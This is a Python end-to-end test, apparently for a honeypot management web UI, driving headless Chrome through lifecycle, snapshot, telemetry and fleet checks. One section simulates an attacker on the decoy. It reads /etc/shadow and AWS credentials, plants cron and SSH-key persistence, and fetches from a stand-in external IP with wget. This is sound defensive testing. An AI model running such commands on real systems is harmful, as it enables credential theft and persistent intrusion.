#!/usr/bin/env python3
"""sothostd · la UI web en un NAVEGADOR REAL (Chrome headless por el protocolo DevTools).

`sothostd-gate.py` habla el protocolo del daemon como lo haria un navegador, pero NO ejecuta la pagina: no prueba que
app.js ande, que xterm.js dibuje la consola, que la CSP no rompa nada, ni que los botones hagan lo que dicen.  Esto si:
abre la pagina de verdad, hace clic en los botones de verdad y teclea en la terminal de verdad.

Es el criterio de salida de la Fase 1 del roadmap, literal: «bootear, ver la consola, resetear y restaurar un snapshot
desde el navegador sin abrir una terminal».

Estado del invitado que se observa (el mismo que en sothostd-gate.py): el campo de contraseña del login del operador
muestra un asterisco por tecla.  Se lee de la terminal de xterm.js (su DOM), no del WebSocket.

Sin Chrome sale SKIP (exit 0).  Usage:
  tools/sothostd-ui-gate.py --bin target/release/sothostd --profile host/profiles/lab.toml [--shots DIR]
"""
import argparse, base64, importlib.util, json, os, re, shutil, subprocess, sys, time

HERE = os.path.dirname(os.path.abspath(__file__))
import sys as _sys
_sys.path.insert(0, HERE)
spec = importlib.util.spec_from_file_location("sg", os.path.join(HERE, "sothostd-gate.py"))
sg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(sg)

FAILS = sg.FAILS
check = sg.check


class CDP:
    """Un cliente DevTools minimo sobre el WebSocket de una pestaña."""
    def __init__(self, port):
        import http.client
        for _ in range(100):
            try:
                c = http.client.HTTPConnection("127.0.0.1", port, timeout=3)
                c.request("GET", "/json/list")
                tabs = json.loads(c.getresponse().read())
                page = next(t for t in tabs if t.get("type") == "page")
                break
            except (OSError, StopIteration, ValueError):
                time.sleep(0.2)
        else:
            raise SystemExit("Chrome no abrio el puerto de DevTools")
        self.ws = sg.WS(port, page["webSocketDebuggerUrl"].split(str(port), 1)[1], origin=None, tls=False)     # DevTools de Chrome: en claro, no es el panel
        self.ws.s.settimeout(150)
        self.n = 0
        self.events = []

    def call(self, method, **params):
        self.n += 1
        mid = self.n
        self.ws.send(json.dumps({"id": mid, "method": method, "params": params}).encode(), 0x1)
        while True:
            op, p = self.ws.recv()
            if op != 1:
                continue
            m = json.loads(p)
            if m.get("id") == mid:
                if "error" in m:
                    raise RuntimeError(f"{method}: {m['error']}")
                return m.get("result", {})
            if "method" in m:
                self.events.append(m)

    def drain(self):
        """Eventos pendientes sin bloquear."""
        self.ws.s.settimeout(0.3)
        try:
            while True:
                op, p = self.ws.recv()
                if op == 1:
                    m = json.loads(p)
                    if "method" in m:
                        self.events.append(m)
        except (OSError, EOFError):
            pass
        self.ws.s.settimeout(150)

    def js(self, expr):
        r = self.call("Runtime.evaluate", expression=expr, returnByValue=True, awaitPromise=True)
        if "exceptionDetails" in r:
            raise RuntimeError(f"JS: {r['exceptionDetails'].get('text')} {r['exceptionDetails'].get('exception', {}).get('description', '')}")
        return r["result"].get("value")

    def shot(self, path):
        d = self.call("Page.captureScreenshot", format="png")["data"]
        open(path, "wb").write(base64.b64decode(d))

    def press_enter(self):
        self.js("document.querySelector('.xterm-helper-textarea').focus()")
        self.call("Input.dispatchKeyEvent", type="keyDown", key="Enter", code="Enter", windowsVirtualKeyCode=13, text="\r", unmodifiedText="\r")
        self.call("Input.dispatchKeyEvent", type="keyUp", key="Enter", code="Enter", windowsVirtualKeyCode=13)

    def type_text(self, text):
        self.js("document.querySelector('.xterm-helper-textarea').focus()")
        for ch in text:
            self.call("Input.dispatchKeyEvent", type="keyDown", text=ch, key=ch, unmodifiedText=ch)
            self.call("Input.dispatchKeyEvent", type="keyUp", key=ch)


def wait_for(fn, timeout, step=0.3):
    end = time.time() + timeout
    v = None
    while time.time() < end:
        v = fn()
        if v:
            return v
        time.sleep(step)
    return v


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bin", required=True)
    ap.add_argument("--profile", required=True)
    ap.add_argument("--port", type=int, default=18490)
    ap.add_argument("--shots", default=None, help="directorio donde guardar capturas de pantalla")
    ap.add_argument("--write", action="store_true", help="Fase 6: habilita la ESCRITURA transaccional ([control] write = true) y prueba el panel «Engaño» con clics reales")
    a = ap.parse_args()

    chrome = shutil.which("google-chrome") or shutil.which("google-chrome-stable") or shutil.which("chromium") or shutil.which("chromium-browser")
    if not chrome:
        print("SKIP · no hay Chrome/Chromium")
        sys.exit(0)

    repo = os.path.dirname(HERE)
    state = f"/tmp/shd-ui-gate-{os.getpid()}"
    os.makedirs(state, exist_ok=True)
    prof = f"{state}.toml"
    import socket as _sk
    with _sk.socket() as _s:
        _s.bind(("127.0.0.1", 0))
        ssh_port = _s.getsockname()[1]
    ptxt = (open(a.profile).read().replace("input = false", "input = true").replace("host_port = 18022", f"host_port = {ssh_port}")
            .replace("../../build/images", os.path.join(repo, "build/images"))
            .replace('templates = "../templates"', f'templates = "{os.path.join(repo, "host/templates")}"'))     # el perfil se copia a /tmp: las plantillas, por ruta absoluta
    if a.write:
        assert "enabled = true\n\n[telemetry]" in ptxt, "el perfil de laboratorio cambio: no se encuentra [control]"
        ptxt = ptxt.replace("enabled = true\n\n[telemetry]", "enabled = true\nwrite = true\n\n[telemetry]")
    open(prof, "w").write(ptxt)
    if a.shots:
        os.makedirs(a.shots, exist_ok=True)
    d = sg.Daemon(a.bin, prof, state, a.port, f"{state}.log")
    api = d.start()
    # El panel es HTTPS con certificado de cliente: Chrome headless no puede importar uno, asi que habla con un puente que hace de la maquina del usuario (tools/mtls_bridge.py).
    import mtls_bridge
    bridge = mtls_bridge.Bridge(a.port, sg.make_ctx(d.auth, "gate-admin"))
    print(f"== daemon en https://127.0.0.1:{a.port} (mTLS) · puente en http://127.0.0.1:{bridge.port} · Chrome {subprocess.run([chrome, '--version'], capture_output=True, text=True).stdout.strip()}", flush=True)

    cport = 9333 + os.getpid() % 500
    cdir = f"{state}.chrome"
    ch = subprocess.Popen([chrome, "--headless=new", "--no-sandbox", "--disable-gpu", "--no-first-run", "--disable-extensions",
                           f"--remote-debugging-port={cport}", f"--user-data-dir={cdir}", "--window-size=1500,1100", "about:blank"],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
    try:
        c = CDP(cport)
        for m in ("Page.enable", "Runtime.enable", "Log.enable"):
            c.call(m)
        c.call("Page.navigate", url=f"http://127.0.0.1:{bridge.port}/")
        wait_for(lambda: c.js("document.readyState") == "complete", 30)
        time.sleep(1.0)

        check("la pagina carga y xterm.js define Terminal", c.js("typeof Terminal") == "function")
        check("la terminal de xterm.js se dibuja en el DOM", c.js("!!document.querySelector('#term .xterm')"))
        check("el tablero muestra el estado «stopped»", c.js("document.getElementById('state').textContent") == "stopped")
        check("el boton Iniciar esta habilitado y Pausar no",
              c.js("!document.querySelector('[data-op=start]').disabled && document.querySelector('[data-op=pause]').disabled"))
        check("la consola dice que la entrada esta habilitada (perfil con input = true)",
              wait_for(lambda: "entrada habilitada" in c.js("document.getElementById('console-flag').textContent"), 10))

        # ── arrancar desde el navegador ──
        c.js("document.querySelector('[data-op=start]').click()")
        check("clic en Iniciar: el tablero pasa a «running»",
              wait_for(lambda: c.js("document.getElementById('state').textContent") == "running", 60))
        rows = lambda: c.js("document.querySelector('#term .xterm-rows').innerText")
        check("la terminal muestra el login del operador (la consola llega al navegador, filtrada)",
              wait_for(lambda: "Password:" in (rows() or ""), 150))
        quiet, last = 0, None
        for _ in range(60):
            t = rows()
            quiet = quiet + 1 if t == last else 0
            last = t
            if quiet >= 4:
                break
            time.sleep(1)
        if a.shots:
            c.shot(os.path.join(a.shots, "1-login.png"))

        # ── el panel del guest (Fase 2): mgmtd, solo lectura, en la pagina ──
        check("el panel «Guest · mgmtd» aparece (el perfil habilita [control])", wait_for(lambda: c.js("!document.getElementById('guest-panel').hidden"), 30))
        check("el panel muestra el enlace conectado, con solo lectura y la autoridad medida",
              wait_for(lambda: "conectado" in c.js("document.getElementById('guest-link').textContent")
                       and "puertos ajenos negados 12/12" in c.js("document.getElementById('guest-link').textContent"), 90),
              c.js("document.getElementById('guest-link').textContent"))
        check("el panel muestra la salud del guest (RAM y uptime real)",
              wait_for(lambda: "RAM" in c.js("document.getElementById('guest-health').innerText")
                       and "uptime" in c.js("document.getElementById('guest-health').innerText"), 30),
              c.js("document.getElementById('guest-health').innerText")[:120])
        check("la tabla de procesos y la de STOs se llenan con datos del guest",
              wait_for(lambda: c.js("document.querySelectorAll('#t-processes tbody tr').length") >= 1 and "tx" in c.js("document.getElementById('t-stos').innerText"), 30))
        check("la cadena de engaño de daVE muestra el acumulado desde el arranque",
              wait_for(lambda: "acumulado" in c.js("document.getElementById('t-dave').innerText"), 30),
              c.js("document.getElementById('t-dave').innerText")[:160])
        check("lo que viene del guest se pone como texto: ninguna celda de las tablas contiene elementos hijos",
              c.js("[...document.querySelectorAll('#guest-panel td')].every(td => td.children.length === 0)"))
        if a.shots:
            c.shot(os.path.join(a.shots, "1b-guest.png"))

        # ── Fase 6 · el panel «Engaño»: cambiar, REVERTIR DESDE LA PAGINA y ver ambas acciones en la auditoria (el criterio de salida, con clics reales) ──
        check("el panel «Engaño» aparece (hay canal de control)", wait_for(lambda: c.js("!document.getElementById('dec-panel').hidden"), 30))
        if not a.write:
            check("sin la escritura habilitada el panel lo DICE y no ofrece aplicar nada",
                  wait_for(lambda: "SOLO LECTURA" in c.js("document.getElementById('dec-link').textContent"), 20)
                  and c.js("['dec-persona-apply','dec-egress-apply','dec-scn-save'].every(i => document.getElementById(i).disabled)"),
                  c.js("document.getElementById('dec-link').textContent"))
        else:
            cfgj = lambda: api.call("GET", "/api/v1/config")[1]
            check("con la escritura habilitada el panel lo dice y la persona vigente es Alpine (0)",
                  wait_for(lambda: "escritura habilitada" in c.js("document.getElementById('dec-link').textContent") and "Alpine (0)" in c.js("document.getElementById('dec-state').innerText"), 40),
                  c.js("document.getElementById('dec-state').innerText")[:200])
            check("el selector de persona lista el catalogo del guest (4) y round-robin",
                  c.js("document.getElementById('dec-persona').options.length") == 5, c.js("document.getElementById('dec-persona').options.length"))
            c.js("document.getElementById('dec-persona').value = '1'")
            c.js("document.getElementById('dec-persona-apply').click()")
            check("clic en Aplicar: la persona cambia EN CALIENTE a Debian (sin sesiones de atacante no pide confirmacion)",
                  wait_for(lambda: "persona: hecho" in c.js("document.getElementById('msg').textContent") and cfgj().get("persona") == 1, 30),
                  (c.js("document.getElementById('msg').textContent"), cfgj()))
            check("el historial de la pagina muestra el cambio «Alpine (0) → Debian (1)» con su boton Revertir",
                  wait_for(lambda: "Alpine (0) → Debian (1)" in c.js("document.getElementById('dec-hist').innerText")
                           and c.js("[...document.querySelectorAll('#dec-hist button')].some(b => b.textContent === 'Revertir')"), 30),
                  c.js("document.getElementById('dec-hist').innerText")[:200])
            c.js("[...document.querySelectorAll('#dec-hist button')].find(b => b.textContent === 'Revertir').click()")
            check("clic en Revertir: la pagina pide CONFIRMACION con su propio dialogo", wait_for(lambda: c.js("document.getElementById('confirm').open"), 10)
                  and "Revertir la transacción" in c.js("document.getElementById('c-title').textContent"))
            c.js("document.getElementById('c-ok').click()")
            check("al confirmar, el cambio se REVIERTE: la persona vuelve a Alpine",
                  wait_for(lambda: "revertido" in c.js("document.getElementById('msg').textContent") and cfgj().get("persona") == 0, 30),
                  (c.js("document.getElementById('msg').textContent"), cfgj()))
            check("la AUDITORIA que muestra la pagina tiene AMBAS acciones (cfg.commit y cfg.revert) y dice que la cadena de hashes esta integra",
                  wait_for(lambda: "cfg.commit" in c.js("document.getElementById('dec-audit').innerText") and "cfg.revert" in c.js("document.getElementById('dec-audit').innerText")
                           and "ÍNTEGRA" in c.js("document.getElementById('dec-audit-flag').textContent"), 30),
                  c.js("document.getElementById('dec-audit').innerText")[:300])
            # el egreso: la pagina muestra por que se pide confirmar, y cancelar no cambia nada
            c.js("document.getElementById('dec-egress').value = 'guarded'")
            c.js("document.getElementById('dec-egress-apply').click()")
            check("«guarded» abre el dialogo de confirmacion con la razon del guest (DNS REAL)",
                  wait_for(lambda: c.js("document.getElementById('confirm').open") and "DNS REAL" in c.js("document.getElementById('c-text').textContent"), 20),
                  c.js("document.getElementById('c-text').textContent")[:200])
            c.js("document.getElementById('c-cancel').click()")
            check("cancelar el dialogo NO cambia el egreso", wait_for(lambda: "cancelado" in c.js("document.getElementById('msg').textContent"), 10) and cfgj().get("egress") == "off", cfgj())
            check("ningun elemento de las tablas del panel contiene HTML armado con datos (solo texto)",
                  c.js("[...document.querySelectorAll('#dec-panel td')].every(td => [...td.children].every(ch => ['BUTTON','SPAN','SELECT','OPTION'].includes(ch.tagName)))"))
            if a.shots:
                c.shot(os.path.join(a.shots, "1c-engano.png"))

        stars = lambda: (lambda m: len(m[-1]) if m else -1)(re.findall(r"Password: (\*+)", rows() or ""))
        def settle(n=3.0):
            time.sleep(n)
            return stars()

        c.type_text("abc")
        N = settle()
        check("teclear EN LA TERMINAL DEL NAVEGADOR llega al invitado (3 teclas => 3 asteriscos)", N == 3, N)

        # ── snapshot y restauracion desde la UI ──
        c.js("document.getElementById('snap-tag').value = 'ui1'")
        c.js("document.getElementById('snap-save').click()")
        check("clic en Guardar: aparece «snapshot guardado»",
              wait_for(lambda: "snapshot guardado" in c.js("document.getElementById('msg').textContent"), 30))
        check("el snapshot aparece en el panel con su etiqueta",
              wait_for(lambda: "ui1" in c.js("document.getElementById('snaps').innerText"), 15))
        c.type_text("defgh")
        M = settle()
        check("el invitado cambio despues del snapshot (8 asteriscos)", M == 8, M)

        c.js("[...document.querySelectorAll('#snaps button')].find(b => b.textContent === 'Restaurar').click()")
        check("restaurar pide CONFIRMACION con un dialogo propio (no con confirm())",
              wait_for(lambda: c.js("document.getElementById('confirm').open"), 10)
              and "ui1" in c.js("document.getElementById('c-text').textContent"))
        if a.shots:
            c.shot(os.path.join(a.shots, "2-confirmar.png"))
        c.js("document.getElementById('c-ok').click()")
        check("confirmar: aparece «snapshot restaurado»",
              wait_for(lambda: "snapshot restaurado" in c.js("document.getElementById('msg').textContent"), 60))
        time.sleep(1.0)
        c.type_text("z")
        R = settle()
        check(f"RESTAURADO DE VERDAD desde el navegador: {N + 1} asteriscos, no {M + 1}", R == N + 1, (N, M, R))
        if a.shots:
            c.shot(os.path.join(a.shots, "3-restaurado.png"))

        # ── pausa, reanudacion, reinicio ──
        c.js("document.querySelector('[data-op=pause]').click()")
        check("clic en Pausar: «paused»", wait_for(lambda: c.js("document.getElementById('state').textContent") == "paused", 15))
        check("en pausa el boton Reanudar esta habilitado",
              c.js("!document.querySelector('[data-op=resume]').disabled && document.querySelector('[data-op=pause]').disabled"))
        c.js("document.querySelector('[data-op=resume]').click()")
        check("clic en Reanudar: «running»", wait_for(lambda: c.js("document.getElementById('state').textContent") == "running", 15))
        c.js("document.querySelector('[data-op=reset]').click()")
        check("Reiniciar pide confirmacion", wait_for(lambda: c.js("document.getElementById('confirm').open"), 10))
        c.js("document.getElementById('c-ok').click()")
        check("confirmar el reinicio: «reiniciada»",
              wait_for(lambda: "reiniciada" in c.js("document.getElementById('msg').textContent"), 20))
        check("el reinicio queda en el panel de eventos",
              wait_for(lambda: "vm.reset" in c.js("document.getElementById('events').innerText"), 15))

        # cancelar NO ejecuta
        c.js("document.querySelector('[data-op=kill]').click()")
        wait_for(lambda: c.js("document.getElementById('confirm').open"), 10)
        c.js("document.getElementById('c-cancel').click()")
        time.sleep(1.5)
        check("cancelar el dialogo de «Matar» NO mata la VM", c.js("document.getElementById('state').textContent") == "running")

        # ── borrar el snapshot y matar ──
        c.js("[...document.querySelectorAll('#snaps button')].find(b => b.textContent === 'Borrar').click()")
        wait_for(lambda: c.js("document.getElementById('confirm').open"), 10)
        c.js("document.getElementById('c-ok').click()")
        check("borrar el snapshot: la lista queda vacia",
              wait_for(lambda: "sin snapshots" in c.js("document.getElementById('snaps').innerText"), 20))

        c.js("document.querySelector('[data-op=kill]').click()")
        wait_for(lambda: c.js("document.getElementById('confirm').open"), 10)
        c.js("document.getElementById('c-ok').click()")
        check("Matar (confirmado): «stopped»", wait_for(lambda: c.js("document.getElementById('state').textContent") == "stopped", 20))
        check("con la VM detenida solo se ofrece Iniciar",
              c.js("!document.querySelector('[data-op=start]').disabled && document.querySelector('[data-op=kill]').disabled"))

        # ── telemetria en la pagina (Fase 3): el stream, el color del sondeo, el arbol que CRECE y el mismo id que el archivo ──
        check("el panel de telemetria existe y esta visible (el perfil la habilita)", wait_for(lambda: c.js("!document.getElementById('tel-panel').hidden"), 20))
        c.js("document.querySelector('[data-op=start]').click()")
        check("Iniciar de nuevo: «running»", wait_for(lambda: c.js("document.getElementById('state').textContent") == "running", 60))
        check("llega el login del operador", wait_for(lambda: "Password:" in (rows() or ""), 240))
        time.sleep(2)
        c.type_text(os.environ.get("SOTOS_OP_PW", "sotdeception")); c.press_enter(); time.sleep(4)
        for _ in range(6):
            c.press_enter(); time.sleep(2)
        check("la tabla de eventos de la pagina se llena con eventos del guest (hora del host, personalidad, tipo, id)",
              wait_for(lambda: c.js("document.querySelectorAll('#tel-rows tr td.mono').length") >= 10, 60))
        c.type_text("dave cpuevade.exe"); c.press_enter()
        check("el sondeo del entorno aparece con su PROPIO color (fila k-probe) y como personalidad Windows (W)",
              wait_for(lambda: c.js("!!document.querySelector('#tel-rows tr.k-probe td.p-W')"), 90))
        check("y la procedencia de daVE (DAVE_PROV) llega al mismo flujo",
              wait_for(lambda: c.js("[...document.querySelectorAll('#tel-rows tr.k-prov')].length") >= 1, 30))
        c.js("document.querySelector('#tel-tabs [data-view=tree]').click()")
        n0 = c.js("document.querySelectorAll('#tel-tree g.node').length") or 0
        c.type_text("fork-bomb"); c.press_enter()
        samples = []
        for _ in range(40):
            samples.append(c.js("document.querySelectorAll('#tel-tree g.node').length") or 0)
            time.sleep(0.4)
        check("el arbol de procesos crece en la pagina al correr un fork-bomb (sin recargar): nunca decrece y termina mas grande",
              samples == sorted(samples) and samples[-1] >= n0 + 3, (n0, samples[:3], "...", samples[-3:]))
        # PASO A PASO: un atacante por el SSH señuelo bifurca de a uno, con pausas; la pagina tiene que mostrar la escalera, no un salto
        from honey_ssh import HoneySession
        hs = HoneySession(ssh_port)
        if check("sesion de atacante abierta por SSH (para ver crecer el arbol de a un proceso)", hs.open()):
            base = c.js("document.querySelectorAll('#tel-tree g.node').length") or 0
            stair = []
            for k in range(6):
                hs.p.stdin.write(b"( ( true ) )\r"); hs.p.stdin.flush()      # dos forks: un subshell dentro de otro
                t_end = time.time() + 1.6
                while time.time() < t_end:
                    stair.append(c.js("document.querySelectorAll('#tel-tree g.node').length") or 0)
                    time.sleep(0.2)
            distintos = sorted(set(stair))
            check("y crece PASO A PASO mientras el atacante bifurca: la pagina muestra una escalera de al menos 4 tamaños distintos, siempre creciendo",
                  len(distintos) >= 4 and stair == sorted(stair) and stair[-1] >= base + 4, (base, distintos[:10]))
            hs.close()
        check("hay aristas de parentesco entre los procesos nacidos", c.js("document.querySelectorAll('#tel-tree path.edge').length") >= 2)
        c.js("document.querySelector('#tel-tabs [data-view=chain]').click()")
        check("la cadena causal dibuja eventos por conexion", wait_for(lambda: c.js("document.querySelectorAll('#tel-chain circle.dot').length") >= 10, 15))
        c.js("document.querySelector('#tel-tabs [data-view=events]').click()")
        c.js("document.getElementById('tel-os').value = 'W'; document.getElementById('tel-os').dispatchEvent(new Event('change'))")
        time.sleep(1.0)
        only_w = c.js("[...document.querySelectorAll('#tel-rows tr td.pers')].every(td => td.textContent === 'W') && document.querySelectorAll('#tel-rows tr td.pers').length > 0")
        check("el filtro por personalidad (Windows) deja SOLO eventos de daVE", only_w)
        c.js("document.getElementById('tel-os').value = ''; document.getElementById('tel-os').dispatchEvent(new Event('change'))")
        # EL CRITERIO DE SALIDA: el mismo evento, en la pagina y en el archivo NDJSON, con identico id
        time.sleep(4)
        ui = c.js("[...document.querySelectorAll('#tel-rows tr')].slice(0, 12).map(tr => [tr.children[0].textContent, tr.children[6].textContent])") or []
        ex_dir = os.path.join(state, "lab-01", "export")
        ex = {}
        for f in sorted(os.listdir(ex_dir)) if os.path.isdir(ex_dir) else []:
            for line in open(os.path.join(ex_dir, f), encoding="utf-8"):
                if line.strip():
                    o = json.loads(line)
                    ex[o["unmapped"]["sotos"]["seq"]] = o["metadata"]["uid"]
        pares = [(int(seq), uid) for seq, uid in ui if seq.isdigit()]
        coinciden = [p for p in pares if ex.get(p[0]) is not None and "#" + str(ex[p[0]]) == p[1]]
        check("EL MISMO EVENTO en la pagina y en el archivo NDJSON, con IDENTICO id (seq y metadata.uid)",
              len(pares) >= 5 and len(coinciden) == len(pares), (pares[:4], [(p[0], ex.get(p[0])) for p in pares[:4]]))
        check("la UI y el archivo no se pisan: los textos del invitado se ven como texto (ninguna celda del flujo tiene elementos hijos)",
              c.js("[...document.querySelectorAll('#tel-rows td')].every(td => td.children.length === 0)"))
        if a.shots:
            c.shot(os.path.join(a.shots, "4-telemetria.png"))

        # ── casos: un atacante entra por SSH de verdad, lee un señuelo y deja persistencia; el panel lo cuenta en palabras ──
        hs = HoneySession(ssh_port)
        if check("un atacante entra por SSH al señuelo", hs.open()):
            hs.run("cat /etc/shadow"); hs.run("cat /root/.aws/credentials"); hs.run("echo '* * * * * /tmp/x' >> /etc/crontabs/root"); hs.run("mkdir -p /root/.ssh; echo 'ssh-ed25519 AAAA x' >> /root/.ssh/authorized_keys"); hs.run("wget -T 2 -q http://203.0.113.9/x")
            time.sleep(1); hs.close()
        row = "[...document.querySelectorAll('#case-rows tr')].find(tr => /SSH/.test(tr.textContent) && +tr.children[8].textContent > 0)"
        check("«Casos» tiene su renglon, con los señuelos que leyo", wait_for(lambda: c.js("!!" + row), 60))
        c.js(row + ".querySelector('button').click()")
        told = lambda: c.js("[...document.querySelectorAll('#case-story li')].map(li => li.textContent).join('\\n')") or ""
        check("y al abrirlo cuenta que leyo /etc/shadow", wait_for(lambda: "/etc/shadow" in told(), 20), told()[:400])
        check("que dejo persistencia, con el cron de Alpine y con su clave", wait_for(lambda: all("dejó persistencia en " + p in told() for p in ("/etc/crontabs/root", "/root/.ssh/authorized_keys")), 20), told()[:400])
        check("y su sesion, cortada de golpe, figura terminada", wait_for(lambda: "terminó" in (c.js(row + ".textContent") or ""), 40))
        check("y que quiso salir a 203.0.113.9", wait_for(lambda: "203.0.113.9" in told(), 20), told()[:400])
        check("la historia es texto: ningun renglon tiene HTML adentro de sus celdas", c.js("[...document.querySelectorAll('#case-story li span')].every(x => x.children.length === 0)"))
        if a.shots:
            c.js("document.getElementById('case-panel').scrollIntoView()"); time.sleep(0.5)
            c.shot(os.path.join(a.shots, "4b-casos.png"))

        # ── la pagina no rompio nada ──
        c.drain()
        errs = []
        for e in c.events:
            if e["method"] == "Runtime.exceptionThrown":
                errs.append(e["params"]["exceptionDetails"].get("text", "") + " " + str(e["params"]["exceptionDetails"].get("exception", {}).get("description", "")))
            elif e["method"] == "Log.entryAdded" and e["params"]["entry"]["level"] == "error":
                errs.append(e["params"]["entry"]["text"])
            elif e["method"] == "Runtime.consoleAPICalled" and e["params"]["type"] == "error":
                errs.append(str(e["params"]["args"][0].get("value", "")))
        errs = [x for x in errs if "WebSocket connection" not in x]   # el daemon cierra WS al matar la VM; es ruido de reconexion
        check("sin excepciones de JavaScript ni violaciones de CSP en la consola del navegador", not errs, errs[:3])
        check("ningun elemento del DOM viene de HTML armado con datos (no hay <script> ni on* en el DOM vivo)",
              c.js("document.querySelectorAll('script:not([src])').length === 0 && document.querySelectorAll('[onclick],[onload],[onerror]').length === 0"))

        # ── Fase 8 · el panel de la FLOTA, con clics reales: lanzar desde una plantilla, verla en el panel, entrar a SU pagina, matarla y destruirla ──
        cells = lambda: c.js("[...document.querySelectorAll('#fleet-table tbody tr')].map(tr => [...tr.children].map(td => td.textContent))") or []
        rowof = lambda name: next((r for r in cells() if r[0].startswith(name)), None)
        check("Fase 8 · el panel «Flota» aparece y lista la instancia por defecto, corriendo",
              wait_for(lambda: not c.js("document.getElementById('fleet-panel').hidden") and (rowof("lab-01") or ["", "", ""])[2] == "running", 30), cells()[:2])
        check("Fase 8 · el panel dice cuanta RAM hay reservada y cuanta queda en el host",
              wait_for(lambda: "RAM reservada" in c.js("document.getElementById('fleet-totals').textContent") and "disponible en el host" in c.js("document.getElementById('fleet-totals').textContent"), 15),
              c.js("document.getElementById('fleet-totals').textContent"))
        check("Fase 8 · el selector de plantillas lista las que cura el admin (decoy-debian entre ellas)",
              wait_for(lambda: c.js("[...document.getElementById('launch-tpl').options].some(o => o.value === 'decoy-debian')"), 15),
              c.js("[...document.getElementById('launch-tpl').options].map(o => o.value)"))
        c.js("document.getElementById('launch-tpl').value = 'decoy-debian'; document.getElementById('launch-prefix').value = 'uigate'; document.getElementById('launch-count').value = '1'")
        c.js("document.getElementById('launch-go').click()")
        check("Fase 8 · clic en Lanzar: aparece la fila «uigate» y pasa a «running» (UNA accion, desde una plantilla)",
              wait_for(lambda: (rowof("uigate") or ["", "", ""])[2] == "running", 90), (c.js("document.getElementById('fleet-msg').textContent"), cells()))
        r = rowof("uigate") or []
        check("Fase 8 · la fila dice la plantilla, 4096 MiB y un puerto del pool (127.0.0.1:181xx→22)",
              len(r) > 5 and r[1] == "decoy-debian" and r[4] == "4096 MiB" and re.search(r"127\.0\.0\.1:181\d\d→22", r[5]) is not None, r)
        check("Fase 8 · y el señuelo de esa instancia responde por su canal de control: persona Debian, egreso off",
              wait_for(lambda: "Debian" in ((rowof("uigate") or [""] * 7)[6]) and "egreso off" in ((rowof("uigate") or [""] * 7)[6]), 120), (rowof("uigate") or [])[6:7])
        check("Fase 8 · ninguna celda de la flota contiene HTML armado con datos (solo texto, enlaces y botones)",
              c.js("[...document.querySelectorAll('#fleet-table td')].every(td => [...td.children].every(ch => ['A','SPAN','BUTTON'].includes(ch.tagName)))"))
        if a.shots:
            c.shot(os.path.join(a.shots, "5-flota.png"))
        # su propia pagina: el nombre, el estado y el panel del guest son LOS DE ESA instancia
        c.js("[...document.querySelectorAll('#fleet-table tbody a')].find(x => x.textContent === 'uigate').click()")
        # el clic navega: hasta que la pagina nueva este, ese elemento no existe
        wait_for(lambda: c.js("(document.getElementById('vm-name') || {}).textContent") == "uigate", 20)
        check("Fase 8 · el enlace de la fila abre la pagina de ESA instancia (?instance=uigate): su nombre y su estado",
              c.js("document.getElementById('vm-name').textContent") == "uigate" and wait_for(lambda: c.js("document.getElementById('state').textContent") == "running", 20),
              (c.js("location.search"), c.js("document.getElementById('vm-name').textContent"), c.js("document.getElementById('state').textContent")))
        check("Fase 8 · y su panel «Guest · mgmtd» muestra el enlace conectado de ESA instancia (todas las llamadas llevan su prefijo)",
              wait_for(lambda: "conectado" in c.js("document.getElementById('guest-link').textContent"), 90), c.js("document.getElementById('guest-link').textContent"))
        sel = c.js("[...document.querySelectorAll('#fleet-table tbody tr.sel')].map(tr => tr.children[0].textContent)")
        check("Fase 8 · el panel de flota marca la fila seleccionada (uigate)", bool(sel) and sel[0].startswith("uigate"), sel)
        # matarla y destruirla desde el panel: pide repetir el nombre
        c.js("[...document.querySelectorAll('#fleet-table tbody tr')].find(tr => tr.children[0].textContent.startsWith('uigate')).querySelector('button.danger').click()")
        check("Fase 8 · «Matar» pide REPETIR EL NOMBRE y el boton Confirmar esta deshabilitado hasta que coincide",
              wait_for(lambda: c.js("document.getElementById('fleet-confirm').open"), 10) and c.js("document.getElementById('fc-ok').disabled") is True)
        c.js("document.getElementById('fc-input').value = 'uigat'; document.getElementById('fc-input').dispatchEvent(new Event('input'))")
        check("Fase 8 · con el nombre a medias sigue deshabilitado", c.js("document.getElementById('fc-ok').disabled") is True)
        c.js("document.getElementById('fc-input').value = 'uigate'; document.getElementById('fc-input').dispatchEvent(new Event('input'))")
        check("Fase 8 · con el nombre exacto se habilita", c.js("document.getElementById('fc-ok').disabled") is False)
        c.js("document.getElementById('fc-ok').click()")
        check("Fase 8 · confirmado, la instancia se detiene", wait_for(lambda: (rowof("uigate") or ["", "", ""])[2] == "stopped", 40), cells())
        c.js("[...document.querySelectorAll('#fleet-table tbody tr')].find(tr => tr.children[0].textContent.startsWith('uigate')).querySelectorAll('button.danger')[0].click()")
        wait_for(lambda: c.js("document.getElementById('fleet-confirm').open"), 10)
        check("Fase 8 · «Destruir» tambien pide el nombre, y avisa que se borra todo", "borra" in c.js("document.getElementById('fc-text').textContent"))
        c.js("document.getElementById('fc-input').value = 'uigate'; document.getElementById('fc-input').dispatchEvent(new Event('input'))")
        c.js("document.getElementById('fc-ok').click()")
        check("Fase 8 · la fila desaparece del panel y el directorio de la instancia, del disco",
              wait_for(lambda: rowof("uigate") is None, 30) and not os.path.exists(os.path.join(state, "uigate")), (cells(), c.js("document.getElementById('fleet-msg').textContent")))
        c.call("Page.navigate", url=f"http://127.0.0.1:{bridge.port}/")
        wait_for(lambda: c.js("document.readyState") == "complete", 30)

        # ── Fase 7 · OTRA persona, con rol de SOLO LECTURA, en el navegador (el criterio de salida, por la pagina) ──
        sg.pki("issue", "--dir", d.auth, "--name", "gate-viewer", "--role", "viewer")
        vb = mtls_bridge.Bridge(a.port, sg.make_ctx(d.auth, "gate-viewer"))
        c.call("Page.navigate", url=f"http://127.0.0.1:{vb.port}/")
        wait_for(lambda: c.js("document.readyState") == "complete", 30)
        wait_for(lambda: c.js("document.getElementById('who').dataset.role") == "viewer", 15)
        check("Fase 7 · la pagina dice quien sos y con que rol: gate-viewer · viewer", c.js("document.getElementById('who').textContent") == "gate-viewer · viewer", c.js("document.getElementById('who').textContent"))
        time.sleep(2)
        btns = c.js("[...document.querySelectorAll('#controls button[data-op]')].map(b => b.disabled)")
        check("Fase 7 · el lector ve TODOS los controles del ciclo de vida deshabilitados (la VM esta " + str(api.status().get("state")) + ")", len(btns) == 7 and all(btns), btns)
